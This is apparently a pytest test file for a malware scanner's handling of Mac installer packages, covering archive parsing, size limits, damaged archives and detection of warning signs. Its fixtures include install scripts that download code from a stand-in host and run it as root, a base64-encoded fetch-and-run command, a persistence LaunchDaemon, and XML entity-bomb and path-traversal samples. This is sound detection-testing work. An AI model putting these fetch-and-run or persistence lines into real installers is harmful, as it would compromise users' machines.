"""Mac installer packages (.pkg): the xar reader, the cpio Payload and Scripts inside, and the
package's own warning signs. Every sample is built here (see samples.build_pkg) and runs nothing."""
import gzip
import random
import struct
import time
import zlib

import pytest

from zscan import analysis, macpkg
from zscan.archives import Budget, Limits, Work, iter_members
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import (EICAR, build_cpio, build_macho, build_pbzx, build_pkg, build_xar, certificate_standin,
                     make_zip, package_info)

TOOL = "Applications/Tool.app/Contents/MacOS/Tool"
INSTALLER = "Developer ID Installer: Example Ltd (ABCDE12345)"


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


def names(data, limits=None):
    return [(m.name, m.data if m.data is not None else m.note) for m in macpkg.members(data, Budget(limits or Limits()))]


def titles(data):
    return {f.title: f for f in macpkg.package_findings(data)}


def scan(scanner, tmp_path, data, name="tool.pkg"):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


# ---------------------------------------------------------------- reading

def test_types_are_recognised():
    assert analysis.detect_type(build_pkg()) == "xar"
    assert analysis.detect_type(build_cpio([("./a", b"x")])) == "cpio"
    assert analysis.detect_type(build_cpio([("./a", b"x")], fmt="newc")) == "cpio"
    assert analysis.detect_type(build_pbzx(build_cpio([("./a", b"x")]))) == "pbzx"


@pytest.mark.parametrize("encoding", ["gzip", "bzip2", "xz", "none"])
def test_every_xar_encoding(encoding):
    data = build_xar({"docs/readme.txt": b"hello", "bin/tool": b"\x7fELF" + b"\0" * 300}, encoding=encoding)
    assert names(data) == [("docs/readme.txt", b"hello"), ("bin/tool", b"\x7fELF" + b"\0" * 300)]


def test_gzip_style_accepts_real_gzip_and_raw_deflate():
    """xar's "application/x-gzip" is a zlib stream, but other writers put real gzip or bare deflate there."""
    decode = macpkg._decoder("application/x-gzip")
    for packed in (zlib.compress(b"hello"), gzip.compress(b"hello"), zlib.compress(b"hello")[2:-4]):
        assert decode(packed, 100, Work(100)) == b"hello"
    with pytest.raises(ValueError):
        decode(b"not compressed at all", 100, Work(100))


@pytest.mark.parametrize("compression", ["gzip", "pbzx", "none"])
@pytest.mark.parametrize("fmt", ["odc", "newc"])
def test_payload_and_scripts_are_unpacked(compression, fmt):
    app = build_macho()
    data = build_pkg({TOOL: app, "Library/LaunchDaemons/com.example.tool.plist": b"<plist/>"},
                     {"postinstall": b"#!/bin/sh\nexit 0\n", "helper.sh": b"echo hi\n"},
                     compression=compression, fmt=fmt)
    got = dict(names(data))
    assert got[f"Payload/{TOOL}"] == app
    assert got["Payload/Library/LaunchDaemons/com.example.tool.plist"] == b"<plist/>"
    assert got["Scripts/postinstall"] == b"#!/bin/sh\nexit 0\n" and got["Scripts/helper.sh"] == b"echo hi\n"
    assert "Payload" not in got and "Scripts" not in got      # unpacked, not handed on as blobs
    assert "Payload/Applications" not in got                  # folders are not members


def test_product_package_with_component():
    data = build_pkg({TOOL: b"tool"}, product=True)
    got = dict(names(data))
    assert set(got) == {"Distribution", "tool.pkg/Bom", "tool.pkg/PackageInfo", f"tool.pkg/Payload/{TOOL}"}


def test_cpio_and_pbzx_on_their_own():
    cpio = build_cpio([(".", None), ("./etc", None), ("./etc/x.conf", b"a=1\n"), ("./bin/run", b"#!/bin/sh\n")])
    for data in (cpio, build_pbzx(cpio), build_pbzx(cpio, chunk=7), build_pbzx(cpio, stored=True)):
        kind = analysis.detect_type(data)
        got = [(m.name, m.data) for m in iter_members(data, kind, Budget(Limits()))]
        assert got == [("etc/x.conf", b"a=1\n"), ("bin/run", b"#!/bin/sh\n")]


def test_what_is_a_file_in_a_xar_archive():
    """7-Zip unpacks all but folders that have contents."""
    files = {"a": b"1", "b/c": b"2", "x": b"in x"}
    for kind in "file", "hardlink", "symlink", "fifo", "character special", "whiteout", "new", "":
        assert names(build_xar(files, types={"x": kind})) == [("a", b"1"), ("b/c", b"2"), ("x", b"in x")]
    assert names(build_xar(files, types={"x": "directory"})) == [("a", b"1"), ("b/c", b"2")]
    # Without contents only what is one is an empty file.
    kinds = {"b": "fifo", "c": "directory", "d": "hardlink", "e": "new"}
    assert names(build_xar(dict.fromkeys("abcdef"), types=kinds)) == [("a", b""), ("f", b"")]


def test_member_names_keep_their_tricks_visible():
    """Paths climbing out of the folder are kept as written, so the archive check sees them."""
    data = build_xar({"../../Library/LaunchAgents/x.plist": b"<plist/>"})
    assert names(data)[0][0] == "../../Library/LaunchAgents/x.plist"


# ---------------------------------------------------------------- limits and damage

def test_bomb_claimed_by_the_table_of_contents():
    data = build_xar({"big": b"\0" * 1000}, sizes={"big": 3 << 30})
    m = next(macpkg.members(data, Budget(Limits())))
    assert m.bomb == 3 and "3.0 GiB" in m.note and m.data is None


def test_members_beyond_the_limits():
    big = bytes(range(256)) * 100
    data = build_xar({"a": big, "b": b"small"})
    assert names(data, Limits(max_member_bytes=1000)) == [
        ("a", "larger than 1000 bytes or the archive size budget, skipped"), ("b", b"small")]
    assert names(data, Limits(max_members=1))[0][1].startswith("only the first 1 of 2 files")


def test_budget_is_shared_with_the_rest_of_the_scan():
    data = build_pkg({f"f{i}": bytes([i]) * 4000 for i in range(5)}, compression="none")
    budget = Budget(Limits(max_total_bytes=10_000))
    got = [(m.name, m.note) for m in macpkg.members(data, budget)]
    skipped = [n for n, note in got if note and "budget" in note]
    assert skipped and budget.used <= 10_000


def test_doctype_is_passed_over():
    """The Mac's own reader does that, too, and leaves out what stands for something else."""
    laughs = (b'<!DOCTYPE xar [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
              b'<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>\n')
    assert names(build_xar({"a&c;": b"x"}, doctype=laughs)) == [("a", b"x")]
    data = build_xar({"PackageInfo": package_info(scripts=["postinstall"])}, doctype=b"<!DOCTYPE xar SYSTEM 'x.dtd'>")
    assert titles(data)["Mac installer package"].detail == "not signed; runs scripts as root while installing: postinstall"


@pytest.mark.parametrize("damage, message", [
    (lambda d: d[:40], "the table of contents lies outside the file"),
    (lambda d: d[:28] + b"\0" * (len(d) - 28), "does not decompress"),
    (lambda d: d[:4] + b"\0\x1c\0\x01" + b"\0" * 16 + d[24:], "not valid XML"),
])
def test_damaged_table_of_contents(damage, message):
    got = names(damage(build_pkg()))
    assert len(got) == 1 and got[0][0] == "" and message in got[0][1]


def test_contents_list_that_is_cut_off():
    raw = b"<xar><toc><file><name>a</name></file><file><name>b</name></file><file><na"
    packed = zlib.compress(raw)
    data = b"xar!" + struct.pack(">HHQQI", 28, 1, len(packed), len(raw), 1) + packed
    (_, note), *rest = names(data)
    assert note.startswith("its table of contents is damaged (") and rest == [("a", b""), ("b", b"")]


def test_member_data_past_the_end_and_unknown_methods():
    data = build_xar({"a": b"x" * 100, "b": b"y" * 100}, encoding="none")
    assert names(data[:-50])[1] == ("b", "its data lies past the end of the file")
    odd = build_xar({"a": b"x"}, encodings={"a": "application/x-made-up"})
    assert names(odd) == [("a", "stored with an unknown method (application/x-made-up), not unpacked")]
    bad = build_xar({"a": b"x" * 100}, encodings={"a": "application/x-bzip2-but-not-really"})
    assert names(bad)[0][1].startswith("unreadable")


def test_fuzzed_packages_never_crash():
    rng = random.Random(7)
    good = build_pkg({TOOL: build_macho()}, {"postinstall": b"#!/bin/sh\ncurl -s https://example.invalid | sh\n"},
                     product=True, compression="pbzx")
    for _ in range(300):
        data = bytearray(good)
        for _ in range(rng.randint(1, 8)):
            data[rng.randrange(len(data))] = rng.randrange(256)
        list(macpkg.members(bytes(data), Budget(Limits())))
        macpkg.package_findings(bytes(data))
    for cut in range(0, len(good), max(1, len(good) // 97)):
        list(macpkg.members(good[:cut], Budget(Limits())))
        macpkg.package_findings(good[:cut])


# ---------------------------------------------------------------- the package's own warning signs

def test_ordinary_package():
    found = titles(build_pkg({TOOL: b"tool"}, {"postinstall": b"#!/bin/sh\n/usr/bin/killall -HUP Dock\n"}))
    assert list(found) == ["Mac installer package"]
    assert found["Mac installer package"].severity == 1
    assert found["Mac installer package"].detail == "not signed; runs scripts as root while installing: postinstall"


def test_signed_product_package():
    data = build_pkg({TOOL: b"tool"}, product=True, certificates=[
        certificate_standin(INSTALLER), certificate_standin("Developer ID Certification Authority", "Apple Root CA"),
        certificate_standin("Apple Root CA", "Apple Root CA")])
    assert titles(data)["Mac installer package"].detail == f"signed by {INSTALLER} (certificate not checked)"


def xar_with(contents_list: str) -> bytes:
    raw = f"<xar><toc>{contents_list}</toc></xar>".encode()
    packed = zlib.compress(raw)
    return b"xar!" + struct.pack(">HHQQI", 28, 1, len(packed), len(raw), 1) + packed


def test_contents_list_made_of_small_pieces():
    # Each line end and each reference reaches the reader by itself, two million of them here.
    begun = time.process_time()
    (entry,) = macpkg.read_toc(xar_with("<file><name>" + "\n&#97;" * 1_000_000 + "</name></file>")).entries
    assert entry.path == "\n".join("a" * 1_000_000)[-macpkg.MAX_NAME:]
    assert time.process_time() - begun < 10


def test_contents_list_with_very_deep_elements():
    deep = "<a>" * 100_000 + "</a>" * 100_000
    listing = f"<signature>{deep}</signature><file>{deep}<name>run.sh</name></file>"
    listing += "<file>" * 9999 + "<name>b.sh</name>" + "</file>" * 9999
    found = macpkg.read_toc(xar_with(listing)).entries
    assert (found[0].path, found[-1].path, len(found)) == ("run.sh", "b.sh", 10_000)


@pytest.mark.parametrize("junk", ["<a/>" * 3_000_000, "<file/>" * 2_100_000, "<b>" + " " * (17 << 20) + "</b>"],
                         ids=["other elements", "files", "too long"])
def test_contents_list_that_is_very_long(junk):
    file = "<file><name>run.sh</name></file>"
    begun = time.process_time()
    data = xar_with(file + junk + file)
    got = names(data, Limits(max_members=5))
    assert ("run.sh", b"") in got
    if junk == "<a/>" * 3_000_000:
        assert got == [("run.sh", b"")] * 2
    else:
        assert got[0] == ("", "only the beginning of its table of contents was read")
    assert time.process_time() - begun < 10


def test_contents_list_that_claims_another_length():
    data = bytearray(xar_with("<file><name>run.sh</name></file>"))
    data[16:24] = struct.pack(">Q", 1 << 40)
    assert names(bytes(data)) == [("run.sh", b"")]


def test_xar_that_is_not_a_package():
    assert macpkg.package_findings(build_xar({"readme.txt": b"hello"})) == []
    assert macpkg.package_findings(b"not xar at all") == []


def test_installer_javascript_that_runs_programs():
    found = titles(build_pkg(product=True, script=(
        "function InstallationCheck() {\n"
        "  system.run('/bin/bash', '-c', 'curl -s https://example.invalid/agent -o /tmp/agent');\n"
        "  return true;\n}")))
    f = found["Installer JavaScript runs programs when the package is opened"]
    assert f.severity == 4 and "before you agree to install" in f.detail
    mild = titles(build_pkg(product=True, script="function InstallationCheck() { system.run('/usr/bin/true'); }"))
    assert mild["Installer JavaScript runs programs when the package is opened"].severity == 3
    plain = titles(build_pkg(product=True, script=(
        "function InstallationCheck() { return system.compareVersions(system.version.ProductVersion, '11.0') >= 0; }")))
    assert list(plain) == ["Mac installer package"]


@pytest.mark.parametrize("script", [
    b"#!/bin/sh\ncurl -fsSL https://example.invalid/i.sh | sudo bash\n",
    b"#!/bin/bash\ncurl -s https://example.invalid/a -o /Users/Shared/a\nchmod +x /Users/Shared/a\n/Users/Shared/a &\n",
    b"#!/bin/zsh\nwget -q -O /tmp/u https://example.invalid/u && chmod 755 /tmp/u && /tmp/u\n",
])
def test_install_script_that_downloads_and_runs(script):
    found = titles(build_pkg(scripts={"postinstall": script}))
    assert found["Install script downloads and runs code as root"].severity == 3
    assert found["Install script downloads and runs code as root"].detail == "postinstall"


def test_download_without_running_is_not_flagged():
    found = titles(build_pkg(scripts={"postinstall": b"#!/bin/sh\ncurl -s -o /tmp/version.txt https://example.invalid/v\n"}))
    assert "Install script downloads and runs code as root" not in found


def test_install_script_with_encoded_commands():
    found = titles(build_pkg(scripts={"preinstall": b"#!/bin/sh\necho 'Y3VybCAtcyBodHRwczovL2V4YW1wbGUuaW52YWxpZC94IHwgc2g=' "
                                                    b"| base64 -D | sh\n"}))
    assert found["Install script runs commands it carries encoded"].detail == "preinstall"


# ---------------------------------------------------------------- scanning

def test_scanning_a_package(scanner, tmp_path):
    plist = (b'<?xml version="1.0" encoding="UTF-8"?>\n<plist version="1.0"><dict>'
             b"<key>Label</key><string>com.example.updater</string>"
             b"<key>ProgramArguments</key><array><string>/Users/Shared/.updater/updater</string></array>"
             b"<key>RunAtLoad</key><true/></dict></plist>\n")
    data = build_pkg({TOOL: build_macho(), "Library/LaunchDaemons/com.example.updater.plist": plist},
                     {"postinstall": b"#!/bin/sh\nlaunchctl load /Library/LaunchDaemons/com.example.updater.plist\n"},
                     product=True, compression="pbzx")
    rep = scan(scanner, tmp_path, data)
    assert rep.file_type == "xar" and rep.verdict == "suspicious"
    assert rep.findings[-1].title == "Mac installer package"
    children = {c.path.split("!", 1)[1]: c for c in rep.children}
    assert children[f"tool.pkg/Payload/{TOOL}"].file_type == "macho"
    daemon = children["tool.pkg/Payload/Library/LaunchDaemons/com.example.updater.plist"]
    assert [f.title for f in daemon.findings] == ["Launch item starts a program from a temporary or shared folder"]
    assert children["tool.pkg/Scripts/postinstall"].verdict == "clean"


def test_malware_in_the_payload_makes_the_package_malicious(scanner, tmp_path):
    rep = scan(scanner, tmp_path, build_pkg({"usr/local/bin/tool": EICAR}))
    assert rep.verdict == "malicious"
    assert any(c.path.endswith("!Payload/usr/local/bin/tool") and c.verdict == "malicious" for c in rep.children)


def test_package_inside_a_zip(scanner, tmp_path):
    rep = scan(scanner, tmp_path, make_zip({"Tool.pkg": build_pkg({"usr/local/bin/tool": EICAR})}), "tool.zip")
    assert rep.verdict == "malicious"
    assert rep.children[0].file_type == "xar"


def test_package_findings_in_the_report(scanner, tmp_path):
    data = build_pkg(scripts={"postinstall": b"#!/bin/sh\ncurl -fsSL https://example.invalid/i.sh | bash\n"})
    rep = scan(scanner, tmp_path, data)
    assert "Install script downloads and runs code as root" in [f.title for f in rep.findings]
    assert rep.verdict == "suspicious"
